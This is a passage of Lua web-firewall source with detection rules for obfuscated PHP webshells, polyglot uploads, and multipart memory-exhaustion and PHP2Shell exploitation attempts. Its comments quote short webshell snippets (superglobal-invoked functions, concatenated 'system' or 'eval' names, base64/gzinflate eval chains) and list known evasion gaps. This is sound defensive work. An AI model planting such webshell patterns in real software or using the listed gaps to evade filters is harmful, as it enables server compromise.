      refused = refused or not mp_upload_name_ok(fld)
      if part or by ~= "php" or fname ~= name then return end
      part = (fld == "" and ",name:empty" or refused and ",name:bad" or "") ..
        (body:sub(math.max(1, s - 3), s - 1):find("\n\r?\n$") and "" or ",head:cut")
    end)
    local out = _M.upload_why_head(body, headers, files, joined)
    out[#out + 1] = "names:" .. count_occurs(lower(body), "filename")
    if by then
      out[#out + 1] = "by:" .. by .. (name:find("[/\\]") and ",slash:1" or "") .. (part or "")
    end
    return table.concat(out, ",")
  end

  -- 414: 402's fields, and how many local and central zip headers the body holds
  function _M.upload_archive_php_why(body, headers)
    headers = headers or {}
    local files = 0
    local joined = each_multipart_field(body, php_content_type(headers), nil, function() files = files + 1 end)
    local out = _M.upload_why_head(body, headers, files, joined)
    out[#out + 1] = "zip:" .. count_occurs(body, "PK\3\4")
    out[#out + 1] = "dir:" .. count_occurs(body, "PK\1\2")
    return table.concat(out, ",")
  end

  -- 439: the longest run of its characters, <length>@<start>, and what it holds
  function _M.php_numeric_xor_why(body)
    local run, at = "", 0
    for a, r in normalize(read(body)):gmatch("()([0-9%(%)%.%^]+)") do
      if #r > #run then run, at = r, a end
    end
    local out = "len:" .. #body
    if at > 0 then out = out .. ",run:" .. #run .. "@" .. at end
    for _, c in ipairs({ { "xor", "^" }, { "dot", "." }, { "open", "(" } }) do
      local n = count_occurs(run, c[2])
      if n > 0 then out = out .. "," .. c[1] .. ":" .. n end
    end
    return out
  end
end

-- 431 — character-pool function-name builder.
-- The signature obfuscator pattern observed in 2026-05-19 wp-themes/bridge
-- compromise sample: a variable holds a random alphanumeric pool, then
-- function names ("gzinflate", "base64_decode", "eval") are assembled by
-- character-index extraction from that pool:
--   $t = "8Njlp26zFZ1PYvUsn…";
--   $f = $t[61].$t[7].$t[34]…;   // ← three+ indexed accesses, concat'd
-- The grammar `$VAR[N].$VAR[N].$VAR[N]` (same variable, 3+ accesses, dot-
-- concatenated) appears in no legitimate PHP idiom — loops are the legit
-- way to read sequential array elements. This catches the entire
-- FOPO / PHP-Obfuscator / Code-Eater class regardless of pool content.
function _M.detect_php_char_pool_obfuscation(body, _headers)
  if not body or body == "" then return nil end

  local cap_len = tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len
  local s = cap(body, cap_len)

  -- Lua's %1 backreference enforces same-variable across all three accesses.
  -- %s* around the dots lets the obfuscator pretty-print without bypassing.
  -- [%w_] (not %w) because PHP var names contain underscores — `%w` in Lua
  -- patterns is `[A-Za-z0-9]` only, so the captured sample's `$t_Ohw` would
  -- otherwise truncate at the underscore and the backreference would fail.
  if s:find("%$([%w_]+)%[%d+%]%s*%.%s*%$%1%[%d+%]%s*%.%s*%$%1%[%d+%]") then
    return "CHAR_POOL_BUILDER"
  end
  return nil
end

-- For a waf_parity line of 431 (why=): how many bytes the Lua had, where the first
-- `$name[digits]` stands and where the first two joined by a dot. Numbers and fixed
-- words, like the other rules' below.
function _M.php_char_pool_why(body)
  local s = cap(body, tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len)
  local out = "len:" .. #body
  local one = s:find("%$[%w_]+%[%d+%]")
  local two = one and s:find("%$[%w_]+%[%d+%]%s*%.%s*%$[%w_]+%[%d+%]", one)
  if one then out = out .. ",idx:" .. one end
  if two then out = out .. ",join:" .. two end
  return out
end

-- 439 — generic phpfuck / numeric-XOR obfuscation blob (logonly). Best-effort,
-- technique-level visibility for a phpfuck payload built against ANY restricted-
-- charset eval() sink (vBulletin runMaths / CVE-2026-61511, custom code, another
-- CMS). It has NO route context, so it relies purely on the blob shape via the
-- shared has_phpfuck_blob helper (tight `[0-9().^]` run + all-three-token) at
-- STRICTER thresholds (min 60 chars, >=4 carets, >=4 concatenation dots) than a
-- route-anchored rule would need. Normalizes the body first so the url-encoded
-- form-POST shape (`%28%28...%5E...`) is decoded before the scan.
--
-- Deliberately LOGONLY and best-effort. An endpoint-anchored BLOCK companion
-- (the vBulletin CVE rule 10015) was removed after it false-positive-banned
-- spaced math forum posts (see has_phpfuck_blob's history note), so this rule
-- must never be promoted above logonly without solving that FP. The block for
-- the vBulletin route is rule 10043, which reads the fields instead. Known limits,
-- all acceptable for logonly visibility: (a) BODY-ONLY — a phpfuck delivered in
-- the GET query string is not scanned here; (b) the tight charset means no-op
-- operators / spaces / letters interspersed in the payload fragment the run and
-- evade; (c) dense spaced numeric math can still log-flag (no ban). The real
-- defence against runMaths RCE is patching vBulletin.
function _M.detect_php_numeric_xor_obfuscation(body, _headers)
  if not body or body == "" then return nil end
  local cap_len = tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len
  local s = normalize(cap(body, cap_len))
  if has_phpfuck_blob(s, 60, 4, 4) then
    return "NUMERIC_XOR_OBFUSCATION"
  end
  return nil
end

-- 432 — full-body polyglot (image/PDF/ZIP magic + PHP opener anywhere).
-- Rule 412 covers the first 64 bytes of multipart parts; this rule covers
-- the case where `<?php` sits further in than 64 bytes after a magic-byte
-- prefix. The 2026-05-19 sample had `%PDF-\n%PDF-\n<?php` (opener at byte
-- 13 — within 412's window) but the class generalises: a JPEG / PNG / GIF
-- / PDF / ZIP that contains `<?php` anywhere in body is malicious. Legit
-- binary files never contain `<?php`.
function _M.detect_php_polyglot_full_body(body, headers)
  if not body or body == "" or #body < 4 then return nil end

  -- Magic byte prefix check — first 16 bytes only. Raw bytes, NEVER
  -- lowercased: image / PDF / ZIP magic is case-sensitive (a real PDF
  -- starts with `%PDF-` not `%pdf-`, JPEG with `\xff\xd8\xff` literally).
  local head = body:sub(1, 16)
  local magic_tag
  if     head:sub(1, 5) == "%PDF-"                 then magic_tag = "PDF"
  elseif head:sub(1, 3) == "\xff\xd8\xff"          then magic_tag = "JPEG"
  elseif head:sub(1, 8) == "\x89PNG\r\n\x1a\n"     then magic_tag = "PNG"
  elseif head:sub(1, 6) == "GIF87a"                then magic_tag = "GIF"
  elseif head:sub(1, 6) == "GIF89a"                then magic_tag = "GIF"
  elseif head:sub(1, 4) == "PK\x03\x04"            then magic_tag = "ZIP"
  elseif head:sub(1, 2) == "BM"                    then magic_tag = "BMP"
  elseif head:sub(1, 4) == "RIFF"                  then magic_tag = "RIFF"
  end
  if not magic_tag then return nil end

  local cap_len = tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len
  -- Lowercase the scan buffer for opener search: PHP openers are
  -- case-insensitive per spec (`<?PHP`, `<?Php` are valid). Mirrors
  -- detect_polyglot_upload (rule 412) which also lowers before opener
  -- match. The magic-byte check above already happened on the raw bytes,
  -- so lowering here is safe — it doesn't affect the gating decision.
  local s = lower(cap(body, cap_len))

  -- has() over literal openers — faster and clearer than pattern matching
  -- when no metacharacter semantics are needed.
  -- `<?php` matched bare (binary-safe); `<?=` requires PHP-expression context
  -- (has_php_short_echo) so a stray 3-byte `<?=` in the magic-prefixed binary
  -- of a legit image / PDF / ZIP can't trip POLYGLOT_DEEP_*.
  if has(s, "<?php") or has_php_short_echo(s)
     or has(s, "<jsp:")
     or s:find("<%%@%s*page")
     or s:find("<script%s+language%s*=%s*['\"]?php") then
    return "POLYGLOT_DEEP_" .. magic_tag
  end
  return nil
end

-- 433 — variable-fed eval-loader with a large base64 literal.
-- The loader-shape fingerprint shared by every PHP obfuscator output:
--   eval($a($b("BASE64_PAYLOAD…")));
-- where $a and $b are variables (the decoder names are hidden by some
-- mechanism — char-pool, concat, string-reverse, gzinflate-of-gzinflate).
-- We don't peer into the payload, just recognise the loader: an `eval`/
-- `assert`/`call_user_func` whose argument starts with `$<var>(`, plus a
-- quoted base64-shaped string of ≥ 200 chars in the same body.
function _M.detect_php_eval_loader_b64(body, _headers)
  if not body or body == "" then return nil end

  local cap_len = tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len
  local s = cap(body, cap_len)
  local ls = lower(s)

  -- Variable-fed terminal call: eval(/assert(/call_user_func( followed by
  -- $varname( within ~32 characters. The %s* allows whitespace between the
  -- opener and the variable call.
  local has_var_eval =
       ls:find("eval%s*%(%s*@?%$[%w_]+%s*%(")
    or ls:find("assert%s*%(%s*@?%$[%w_]+%s*%(")
    or ls:find("call_user_func%s*%(%s*@?%$[%w_]+")
    or ls:find("call_user_func_array%s*%(%s*@?%$[%w_]+")
  if not has_var_eval then return nil end

  -- Find a quoted base64-shaped literal ≥ 200 chars. Iterate balanced
  -- quotes and length-check the inner content.
  local min_len = 200
  local function looks_b64(inner)
    if #inner < min_len then return false end
    -- Allow newlines / whitespace inside; require ≥ 90% base64 alphabet
    -- to tolerate the occasional decorator char.
    local b64_chars = 0
    local total = 0
    for i = 1, #inner do
      local c = inner:byte(i)
      total = total + 1
      if (c >= 0x30 and c <= 0x39)   -- 0-9
         or (c >= 0x41 and c <= 0x5a) -- A-Z
         or (c >= 0x61 and c <= 0x7a) -- a-z
         or c == 0x2b or c == 0x2f or c == 0x3d then -- + / =
        b64_chars = b64_chars + 1
      end
    end
    return b64_chars * 10 >= total * 9
  end

  -- Scan for both " and '-quoted literals.
  for blob in s:gmatch('%b""') do
    if #blob >= min_len + 2 and looks_b64(blob:sub(2, -2)) then
      return "EVAL_LOADER_B64"
    end
  end
  for blob in s:gmatch("%b''") do
    if #blob >= min_len + 2 and looks_b64(blob:sub(2, -2)) then
      return "EVAL_LOADER_B64"
    end
  end

  return nil
end

-- For a waf_parity line of 433 (why=): how many bytes the Lua had, where the first
-- call of each name stands (whatever it is given), and the longest string between
-- two quotes of a kind (its length @ where its first quote stands).
function _M.php_eval_loader_b64_why(body)
  local s = cap(body, tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len)
  local ls, out = lower(s), "len:" .. #body
  for _, c in ipairs({ { "eval", "eval" }, { "assert", "assert" }, { "cuf", "call_user_func" },
                       { "cufa", "call_user_func_array" } }) do
    local at = ls:find(c[2] .. "%s*%(")
    if at then out = out .. "," .. c[1] .. ":" .. at end
  end
  for _, q in ipairs({ { "dq", '"[^"]*"' }, { "sq", "'[^']*'" } }) do
    local n, from, a, b = -1, nil, s:find(q[2])
    while a do
      if b - a - 1 > n then n, from = b - a - 1, a end
      a, b = s:find(q[2], b + 1)
    end
    if from then out = out .. "," .. q[1] .. ":" .. n .. "@" .. from end
  end
  return out
end

-- 434 — superglobal-fed callable (modern minimalist webshell).
-- The PHP-webshell shape that defeats every literal `eval(`/`system(`
-- substring scanner because the dangerous primitive is *invoked* via a
-- superglobal, not named:
--   <?php $_GET['c']($_GET['p']);
--   <?php $_REQUEST['f']();
--   <?php $f = $_POST['x']; $f();           ← assigned form, not in this rule
-- We catch the direct form (no assignment required): a superglobal
-- subscript immediately followed by a `(` is the function-call grammar
-- in PHP, and no legitimate framework uses an unfiltered superglobal as
-- the callable. Also covers $_SERVER['HTTP_X_*']( — the header-named
-- callable variant used by stealthier shells.
function _M.detect_php_superglobal_callable(body, _headers)
  if not body or body == "" then return nil end

  local cap_len = tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len
  local s = cap(body, cap_len)

  if s:find("%$_GET%s*%[[^%]]+%]%s*%(")     then return "SG_GET_CALL"     end
  if s:find("%$_POST%s*%[[^%]]+%]%s*%(")    then return "SG_POST_CALL"    end
  if s:find("%$_REQUEST%s*%[[^%]]+%]%s*%(") then return "SG_REQUEST_CALL" end
  if s:find("%$_COOKIE%s*%[[^%]]+%]%s*%(")  then return "SG_COOKIE_CALL"  end

  -- $_SERVER['HTTP_X_*']( — header-named callable, common in
  -- magic-header-triggered shells.
  for key in s:gmatch("%$_SERVER%s*%[([^%]]*)%]%s*%(") do
    if has(key, "HTTP_") then return "SG_SERVER_HTTP_CALL" end
  end
  return nil
end

-- For a waf_parity line of 434 (why=): where the first of each name stands, called
-- or not, and how many bytes the Lua had. Numbers and fixed words.
function _M.php_superglobal_callable_why(body)
  local s = cap(body, tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len)
  local out = "len:" .. #body
  for _, name in ipairs({ "GET", "POST", "REQUEST", "COOKIE", "SERVER" }) do
    local at = s:find("$_" .. name, 1, true)
    if at then out = out .. "," .. lower(name) .. ":" .. at end
  end
  return out
end

-- 435 — concatenated function-name eval.
-- The function-name version of canary 421's split-string trick:
--   $a = "sys" . "tem"; $a($_GET['c']);
--   $f = "ev" . "al";   $f($payload);
-- A short quoted-string concatenation (each piece ≤ 6 chars, lowercase
-- alpha+underscore only) is assigned to a variable that is then invoked
-- with `()`. Tight character class disqualifies path concats like
-- "/var" . "/log" and template-engine method-name builds, both of which
-- would otherwise have the same grammar.
function _M.detect_php_concat_funcname_eval(body, _headers)
  if not body or body == "" then return nil end

  local cap_len = tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len
  local s = cap(body, cap_len)

  -- Match $var = "p1"."p2" with both pieces alpha+underscore, len 1-6.
  -- gmatch lets us check every assignment in the body, not just the first.
  for var, p1, p2 in s:gmatch("%$([%w_]+)%s*=%s*['\"]([%a_][%a_]?[%a_]?[%a_]?[%a_]?[%a_]?)['\"]%s*%.%s*['\"]([%a_][%a_]?[%a_]?[%a_]?[%a_]?[%a_]?)['\"]") do
    if var and p1 and p2 then
      -- The combined string must look like a function name (no /, no
      -- digits, no spaces). The %a/%_ char class already enforces this
      -- per piece; this is a paranoia check.
      local joined = p1 .. p2
      if joined:match("^[%a_]+$") then
        -- Variable invocation later in body: `$var(` not preceded by `>`
        -- (so we don't match method calls $obj->$var()).
        local call_pat = "[^>]%$" .. var .. "%s*%("
        if s:find(call_pat) or s:find("^%$" .. var .. "%s*%(") then
          return "CONCAT_FUNCNAME_CALL"
        end
      end
    end
  end
  return nil
end

-- For a waf_parity line of 435 (why=): how many bytes the Lua had, where the first
-- string joined to another ends (its closing quote), and the first `$name(`.
function _M.php_concat_funcname_why(body)
  local s = cap(body, tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len)
  local out = "len:" .. #body
  local join = s:find("['\"]%s*%.%s*['\"]")
  local call = s:find("%$[%w_]+%s*%(")
  if join then out = out .. ",join:" .. join end
  if call then out = out .. ",call:" .. call end
  return out
end

-- 436 — multi-decode chain (3+ decoder primitives in proximity).
-- The classic obfuscator-loader pattern when the decoder names ARE
-- substrings of the source (older obfuscators, hand-rolled droppers):
--   eval(gzinflate(base64_decode(strrev($payload))))   ← 4 decoders, ≤80 chars
-- Counts distinct decoder primitives within a 300-byte window; 3+
-- → fire. Window-gated to suppress FPs from legit code that uses
-- several decoders across hundreds of lines of unrelated logic.
-- "pack" omitted: it is a substring of "unpack", which is common in legit
-- binary-parsing code. The three-in-300 threshold doesn't protect against
-- unpack + two real decoders triggering a false positive.
local DECODE_PRIMITIVES = {
  "base64_decode", "gzinflate", "gzuncompress", "gzdecode",
  "str_rot13", "strrev", "hex2bin", "convert_uudecode",
  "bzdecompress",
}
function _M.detect_php_decode_chain(body, _headers)
  if not body or body == "" then return nil end

  local cap_len = tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len
  local s = lower(cap(body, cap_len))

  -- Collect first-occurrence positions of each decoder primitive,
  -- gated on `(` so prose / variable-name false hits (`my_strrev_helper`)
  -- don't count.
  local positions = {}
  for _, name in ipairs(DECODE_PRIMITIVES) do
    local pos = s:find(name .. "%s*%(")
    if pos then positions[#positions + 1] = pos end
  end
  if #positions < 3 then return nil end

  table.sort(positions)
  -- Window check: any three of the collected positions within 300 bytes.
  for i = 1, #positions - 2 do
    if positions[i + 2] - positions[i] <= 300 then
      return "DECODE_CHAIN"
    end
  end
  return nil
end

-- For a waf_parity line of 436 (why=): how many bytes the Lua had, and where the
-- first call of each decoder stands.
function _M.php_decode_chain_why(body)
  local s = lower(cap(body, tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len))
  local out = "len:" .. #body
  for _, name in ipairs(DECODE_PRIMITIVES) do
    local at = s:find(name .. "%s*%(")
    if at then out = out .. "," .. name .. ":" .. at end
  end
  return out
end

-- 437/438 — encoded `<?php` opener in a body.
-- An encoded PHP opener is a smuggling signal ONLY when the encoding is one a
-- normal client does not emit for content. Audit F16 removed the URL, HTML-
-- entity and JS-unicode forms because they are exactly how legit content is
-- transported, not evasion — a challenge on them broke real comment/forum/API
-- POSTs (the FP this rule kept generating):
--   • %3c%3fphp / %3c%3f=  — an application/x-www-form-urlencoded body is
--     url-encoded IN ITS ENTIRETY, so a user who types `<?php` into ANY form
--     field (blog comment, contact form, forum, paste tool) yields `%3c%3fphp`:
--     the normal on-wire encoding, indistinguishable from evasion. And the WAF
--     already unwraps it — the PHP webshell-body scorer (rule 404,
--     detect_php_webshell_body) normalize()-url-decodes the body, so a
--     marker-bearing payload (`<?php system($_GET…`) is caught by it (scores
--     <?php + exec-marker + superglobal, at challenge) regardless of this rule.
--   • &lt;?php / &#60;&#63;php — rich-text editors HTML-escape pasted code.
--   • the JS `\uXXXX` unicode-escape opener form — Go's encoding/json (and many
--     JS encoders) escape a literal `<` to its `\u`-prefixed unicode form by
--     DEFAULT, so a JSON API echoing user content that mentions `<?php` trips it.
-- What remains are the two forms a normal browser/JSON client never produces,
-- so they stay attack-shaped with ~zero FP:
--   • 438 B64_PHP_OPENER — base64("<?php") = PD9waHA, matched case-sensitively
--     at a base64 value boundary (see below).
--   • 437 JS_HEX_OPENER — \x3c\x3fphp, a raw \xNN byte-escape. A url-encoded
--     backslash is %5c (so a form body cannot carry a literal \x3c), and
--     normalize() does NOT unwrap \xNN — so rule 404 never sees a bare hex
--     opener; 437 is the only coverage for a MARKERLESS hex opener (a
--     marker-bearing one is still caught by 404), worth keeping.
--
-- The first value decides, base64 before hex. The second is 437's own answer, also
-- behind a base64 opener: the native engine answers the two rules apart, and its
-- shadow compares each (cfm_waf.lua, check 59).
function _M.detect_php_encoded_opener(body, _headers)
  if not body or body == "" then return nil end

  local cap_len = tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len
  local raw = cap(body, cap_len)   -- original case — base64 is case-sensitive
  local s   = lower(raw)           -- lowercased — for the \x hex-escape form

  -- Base64 openers are matched case-SENSITIVELY and only at a base64 value
  -- boundary (string start, or right after a non-base64 separator). base64
  -- uses a case-sensitive alphabet and a real smuggled opener is the START
  -- of a base64 payload value (`p=PD9waHA0...`). Lowercasing + mid-blob
  -- substring matching collided with legitimate base64 data — a Google
  -- product-feed module whose product text contained code samples
  -- (techking.gr OpenCart, 2026-05). Same FP class as rule 326's `rO0AB`.
  -- base64/base64url continuation chars: A-Za-z0-9 + / - _  (NOT `=` padding).
  local function b64_opener(needle)
    if raw:sub(1, #needle) == needle then return true end
    return raw:find("[^%w+/_-]" .. needle) ~= nil
  end
  local hex = has(s, "\\x3c\\x3fphp") and "JS_HEX_OPENER" or nil
  if b64_opener("PD9waHA")            then return "B64_PHP_OPENER", hex end  -- base64("<?php") → 438
  -- base64("<?=") = "PD89" (4 chars) intentionally NOT matched: a 4-char base64
  -- prefix is too short to be reliable — it collides with legitimate base64
  -- values (Jetpack / WordPress.com xmlrpc sync, Contact Form 7 submissions).
  -- A 2026-06-25 five-server log review found "PD89" 6/6 false positives and 0
  -- real hits, so removing it lets rule 438 run at `challenge` without FPs.
  -- 437: JS `\x` hex-escape opener only. The URL (`%3c%3fphp`), HTML-entity
  -- (`&lt;?php`) and JS-unicode (`<…`) forms were REMOVED (audit F16) —
  -- they match the normal on-wire encoding of legit content and marker-bearing
  -- payloads in them are already caught by rule 404 (detect_php_webshell_body)
  -- on its url-decoded body (see header comment).
  return hex, hex
end

-- For a waf_parity line of 437 / 438 (why=): where the first of each opener stands,
-- at a boundary or not, and how many bytes the Lua had. Numbers and fixed words.
function _M.php_encoded_opener_why(body)
  local s = cap(body, tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len)
  local out = "len:" .. #body
  local b64, hex = s:find("PD9waHA", 1, true), lower(s):find("\\x3c\\x3fphp", 1, true)
  if b64 then out = out .. ",b64:" .. b64 end
  if hex then out = out .. ",hex:" .. hex end
  return out
end





-- Rules 10021 / 10022 — CVE-2026-109618 ("RCE via OOM corruption",
-- GHSA-w8hw-w9fx-j79w), PHP < 8.2.35 / 8.3.36 / 8.4.27 / 8.5.12, plus the OOM
-- producer that the related CVE-2026-109619 (GHSA-6wmf-4rv5-p3rp, session
-- upload progress) needs. Source: the two php-src advisories published
-- 2026-10-21. PHP leaves request memory half-initialised when an allocation
-- fails during the automatic multipart parse at request startup, and shutdown
-- then uses it (mod_php RCE confirmed with default limits). The advisory names
-- four request shapes that drive that parse into memory_limit:
--
--   10021 (armed), read from the body:
--   PART_HEADERS  a part with more than MP_OOM_MAX_PART_HEADERS header lines:
--                 their in-PHP form is far bigger than on the wire. A real
--                 part carries Content-Disposition and maybe Content-Type.
--   EMPTY_FILES   MP_OOM_MAX_EMPTY_FILES or more file controls with an empty
--                 filename (not counted by max_file_uploads, each still
--                 builds a $_FILES metadata entry). Shallow ones are cheap
--                 (1000 cost PHP 8.3 about 1 MB), so the bar sits well above
--                 real forms; a dense attack still fits ~200 in the window.
--   NESTING       a FILE part's name nested deeper than MP_OOM_MAX_NESTING
--                 levels (the advisory's multiplier: 200 empty files cost
--                 8 MB at depth 16, 30 MB at 60), or a plain field's deeper
--                 than MP_OOM_MAX_FIELD_NESTING. Real file inputs are shallow;
--                 plain fields are not always (Drupal Paragraphs adds 3 per
--                 level, axios / Inertia FormData nests whole objects), and
--                 PHP accepts up to max_input_nesting_level (64).
--   OVERLAP       not the advisory's: parts inside one another, past the
--                 bound here or in multipart_rescue. No client sends it.
--
--   10022 (edge block, ban held), from the request head:
--   NO_CL         a multipart POST with no Content-Length that nginx streams
--                 to the origin as it is: PHP then sees no length, and the
--                 body passes the post_max_size check. A body read in full
--                 first (by cfm.lua, or buffered by `location /`) goes
--                 upstream with a real Content-Length, so cfm.lua flags only
--                 one the edge never read (its no_body_length).
--
-- The structural legs read only the body cfm.lua handed over
-- (waf_body_max_len, 32 KB by default). PHP frees a part's headers before the
-- next one, so ONE abusive part after 32 KB of padding is enough and is not
-- seen here: this catches the exploit as published and unpadded copies of it,
-- and is no substitute for the PHP update. A part is read from EVERY
-- boundary line in the body (mp_boundary_lines), wherever it starts: PHP's
-- find_boundary can resume anywhere (after a part it skips, or mid-file
-- after a MAX_FILE_SIZE cut), and a line scan missed a part placed at such a
-- point. That is a superset of the parts PHP opens (a closing `--<bnd>--`
-- does not end it, nor does a garbled part); it can only add detections.
-- Headers are read like rfc1867.c (mp_part_head: the FIRST
-- Content-Disposition with its own continuation lines).
local MP_OOM_MAX_PART_HEADERS    = 16
local MP_OOM_MAX_EMPTY_FILES     = 128
local MP_OOM_MAX_NESTING         = 16
local MP_OOM_MAX_FIELD_NESTING   = 32
_M.MP_OOM_LIMITS = {
  part_headers  = MP_OOM_MAX_PART_HEADERS,
  empty_files   = MP_OOM_MAX_EMPTY_FILES,
  nesting       = MP_OOM_MAX_NESTING,
  field_nesting = MP_OOM_MAX_FIELD_NESTING,
}

local function mp_oom_structure(b, ct_raw)
  local bnd = php_mp_boundary(ct_raw)
  if not bnd then return nil end
  local n, empty_files, tag = #b, 0, nil
  local left = 2 * n + 8192  -- header bytes read
  mp_boundary_lines(b, bnd, function(hs)
    local p, has_cd, name, filename, lines = mp_part_head(b, hs, n, MP_OOM_MAX_PART_HEADERS + 1)
    if lines > MP_OOM_MAX_PART_HEADERS then tag = "PART_HEADERS"; return true end
    left = left - (p - hs)
    if left < 0 then tag = "OVERLAP"; return true end
    if not has_cd then return false end
    local _, depth = (name or ""):gsub("%[", "")
    if depth > (filename and MP_OOM_MAX_NESTING or MP_OOM_MAX_FIELD_NESTING) then tag = "NESTING"; return true end
    if filename == "" then
      empty_files = empty_files + 1
      if empty_files >= MP_OOM_MAX_EMPTY_FILES then tag = "EMPTY_FILES"; return true end
    end
    return false
  end)
  return tag
end

function _M.detect_cve_php_multipart_oom(method, body, headers)
  if method ~= "post" or not body or body == "" then return nil end
  local ct_raw = php_content_type(headers or {})
  if php_media_type(ct_raw) ~= "multipart/form-data" then return nil end
  local tag = mp_oom_structure(body, ct_raw)
  if tag then return tag end
  local _, over = each_multipart_field(body, ct_raw, nil, nil)
  return over and "OVERLAP" or nil
end

-- no_length: the request declared no body length and the edge never read
-- it (cfm.lua's waf ctx no_body_length). A caller that does not know passes nil,
-- and the rule stays off (the panel gate).
function _M.detect_cve_php_multipart_no_length(method, headers, no_length)
  if method ~= "post" or not no_length then return nil end
  if php_media_type(php_content_type(headers or {})) ~= "multipart/form-data" then return nil end
  return "NO_CL"
end

-- Rules 10023 / 10024 — CVE-2026-109619 (GHSA-6wmf-4rv5-p3rp) as it is
-- exploited in the wild: the public PHP2Shell tool drives PHP's session
-- upload progress (a multipart field named after session.upload_progress.name,
-- PHP_SESSION_UPLOAD_PROGRESS by default). Its requests carry none of the
-- 10021 shapes: on 2026-10-21 they passed this edge to the origin, where
-- Imunify360 stopped them (orion 120.gr, mars 11ads.gr; 3deers.studio
-- answered 200). Sources: Imunify360 WAF ruleset 8.85 (rules 77318849,
-- 77866818, 77236259) and this fleet's own edge logs (ua="php2shell-scanner").
--
--   10023 (armed), the request head: the tool's User-Agent (`php2shell-…`) or
--          one of its multipart boundaries.
--   10024 (armed), the body: a multipart field or file part named
--          PHP_SESSION_UPLOAD_PROGRESS (any case: PHP compares it exactly,
--          so this is a superset) with neither a same-site Referer nor a
--          same-site Origin (NO_REFERER, XSITE), or with one but without a
--          same-site Sec-Fetch-Site (NO_FETCH_METADATA: a forged Referer).
--          A browser's own upload-progress form sends all of them, so that
--          request (SAME_SITE) is logonly telemetry. Beyond Imunify's
--          Referer test: Origin (a browser sends it on a POST; under
--          `Referrer-Policy: no-referrer` it is "null" and there is no
--          Referer, which with Sec-Fetch-Site same-origin is SAME_SITE too),
--          Fetch Metadata (the scanner forged a same-site Referer here), and
--          for Sec-Fetch-Site same-site a Referer / Origin on the parent or a
--          sibling host (www.example.gr posting to example.gr).
--          A browser without Fetch Metadata (Safari < 16.4) posting its own
--          upload-progress form is blocked (NO_FETCH_METADATA): a rare field
--          on a rare browser, against a Referer the scanner already forges.
--
-- Neither one fixes PHP: `session.upload_progress.enabled = 0` and the PHP
-- update do. A tool that renames itself passes 10023; one that forges a
-- same-site Referer AND Sec-Fetch-Site passes 10024, as does a progress field
-- placed past the scanned window (waf_body_max_len, 32 KB) or a body the edge
-- never read (a large one off the read allowlist; length-less ones are 10022's).

-- 10023: the boundary values PHP2Shell sends (Imunify 77318849), lowercased:
-- B7kQpoc61N, UctxPoc20NN, up to 70 dashes + nphp618/619, and any run of
-- [-0-9a-z_.] (up to 80) before "php2shell".
local function php2shell_boundary(v)
  if v:find("^b7kqpoc61%d$") or v:find("^uctxpoc20%d%d$") then return true end
  local dashes = v:match("^(%-*)nphp61[89]")
  if dashes and #dashes <= 70 then return true end
  local pre = v:match("^([%-%w_.]*)php2shell")
  return pre ~= nil and #pre <= 80
end

function _M.detect_cve_php2shell_tool(headers)
  headers = headers or {}
  local ua = lower(header_string(headers["user-agent"] or headers["User-Agent"]) or "")
  if ua:find("^php2shell%-") then return "TOOL_UA" end
  local ct = lower(php_content_type(headers))
  if not (ct:find("poc", 1, true) or ct:find("php", 1, true)) then return nil end
  for v in (" " .. ct):gmatch("[;,%s]boundary%s*=%s*\"?([^\";,%s]*)") do
    if php2shell_boundary(v) then return "TOOL_BOUNDARY" end
  end
  return nil
end

-- 10024: the field name as PHP registers it, compared lowercased. It is read
-- from the multipart parse, never found in the raw body: PHP joins a name
-- split across header lines (a continuation line, the 5120-byte line cut),
-- so it need not appear whole anywhere (field_gate_open).
local UPLOAD_PROGRESS_NAME = "php_session_upload_progress"

-- The host of an absolute URL (a Referer or an Origin), lowercased, without
-- userinfo, port or a trailing dot; nil for anything else ("null", a
-- relative Referer).
local function url_host(s)
  local auth = s and s:match("^%a[%w+.%-]*://([^/?#]*)")
  if not auth or auth == "" then return nil end
  return (lower(strip_host_port((auth:gsub("^.*@", "")))):gsub("%.$", ""))
end

-- A request header, lowercased, from either spelling of its name; "" if absent.
local function hdr_lower(headers, name, canon)
  return lower(header_string(headers[name] or headers[canon]) or "")
end

-- The request's own host as the browser named it (the Host header, else the
-- edge's), lowercased, without a port or a trailing dot; "" when unknown.
local function request_host(headers, req_host)
  local host = header_string(headers["host"] or headers["Host"])
  if host == "" then host = req_host or "" end
  return (lower(strip_host_port(host)):gsub("%.$", ""))
end

-- Same site for Sec-Fetch-Site same-site: equal, one under the other, or
-- siblings under a parent that still has a dot (a.example.gr / b.example.gr,
-- not example.gr / other.gr). An approximation of the registrable domain;
-- a sibling under a public suffix such as com.gr also passes, and only to
-- logonly, with the browser's own same-site header.
local function parent(h) return h:match("^[^.]+%.(.+%..+)$") end
local function same_site(a, b)
  if not a or not b then return false end
  if a == b then return true end
  if a:sub(-#b - 1) == "." .. b or b:sub(-#a - 1) == "." .. a then return true end
  local pa = parent(a)
  return pa ~= nil and pa == parent(b)
end

-- Rule 330's other gate, asked only once its markup matched: did one of the
-- site's own pages, or a program with a key of its own, send this POST? Every
-- legitimate hit of the logonly burn-in (2026-11-06 .. 12-27, 8 nodes) was an
-- editor or an admin screen CFM does not know (Moodle, CS-Cart, WHMCS, custom
-- shops), and each one carried its own site's Referer; the payload scanners
-- carried none, or a search engine's. An FP filter like xss_body_admin_request,
-- not a control: a client that forges a Referer passes, unlogged.
--   * a same-site Referer or Origin (same_site: www. / apex and siblings too);
--   * neither, but a browser's own same-site Sec-Fetch-Site (a page under
--     Referrer-Policy: no-referrer, whose Origin is then "null");
--   * an API credential header (a webhook's X-…-Signature, X-Api-Key, a
--     plugin's X-…-Token; not a CSRF token, which says nothing of a client);
--   * /xmlrpc.php: a WordPress app posting an article sends its login in the
--     body and cannot solve a challenge.
function _M.xss_body_own_client(uri, headers, req_host)
